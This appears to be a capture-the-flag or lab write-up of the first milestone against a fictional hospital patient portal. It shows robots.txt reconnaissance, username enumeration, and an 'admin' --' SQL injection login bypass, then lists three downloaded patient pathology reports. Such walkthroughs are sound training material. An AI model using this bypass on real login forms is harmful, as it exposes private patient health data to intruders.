# Milestone 1 — Initial Access

## Objective
Identify an entry point into the patient portal and
retrieve the three confidential lab reports.

## Step 1 — Reconnaissance via robots.txt

Command:
curl https://medirozahospital.com/robots.txt

Result:
Disallow: /patient/
Disallow: /staff/
Disallow: /old/

![robots.txt curl output](../screenshots/m1/00-robots-txt-curl.png)

Finding: The robots.txt file revealed three directories the
site owner did not want indexed. /patient/ became the
target for Milestone 1. /old/ later became relevant to
Milestone 3.

## Step 2 — Locate the login page

URL: https://medirozahospital.com/patient/login.php

The /patient/ path from robots.txt led directly to a
patient login form.

## Step 3 — Username enumeration

Test 1:
Username: bob
Password: test123
Response: "Username not found"

Test 2:
Username: admin
Password: test123
Response: "Incorrect password"

Finding: The application returns two different error
messages depending on whether the username exists. This
confirms "admin" is a valid account and constitutes a
username enumeration vulnerability (CWE-204).

## Step 4 — SQL injection test

Input:
Username: admin'
Password: test123

Response:
Warning: mysqli_query(): You have an error in your SQL
syntax; check the manual that corresponds to your MySQL
server version for the right syntax to use near ''' at
line 1

![SQL injection error](../screenshots/m1/01-sqli-error.png)

Finding: The single quote broke the SQL query syntax and
triggered a raw database error. This confirms the login
form is vulnerable to SQL injection — user input is being
concatenated directly into the query without sanitisation
or parameterisation.

## Step 5 — Authentication bypass

Payload:
Username: admin' --
Password: anything

![Login bypass payload entered](../screenshots/m1/02-login-bypass-payload.png)

How it works: The single quote closes the string literal
in the SQL query. The double dash (--) comments out the
rest of the query, including the password check. The
database effectively evaluates "WHERE username = 'admin'"
with no password condition, logging in as admin without
a valid password.

Result: Successfully authenticated. Portal loaded at
https://medirozahospital.com/patient/portal.php showing
3 lab reports.

## Step 6 — Download the reports

Downloaded:
- patient_report_1.pdf — Pathology Report, S. Dlamini (LR-2024-1187)
- patient_report_2.pdf — Pathology Report, P. Reddy (LR-2024-1192)
- patient_report_3.pdf — Pathology Report, E. Thompson (LR-2024-1205)

![Patient portal with 3 reports listed](../screenshots/m1/03-portal-reports-list.png)
All three files are described as password-protected
PDFs on the portal.

## Vulnerabilities Confirmed

1. Username enumeration — login.php (Medium)
2. SQL injection authentication bypass — login.php (Critical)
3. Unauthorised access to encrypted patient PDF reports
   following the bypass (High)

## Evidence
- screenshots/m1/00-robots-txt-curl.png
- screenshots/m1/01-sqli-error.png
- screenshots/m1/02-login-bypass-payload.png
- screenshots/m1/03-portal-reports-list.png

## Status
Milestone 1 completed. Access obtained and all three
reports downloaded.
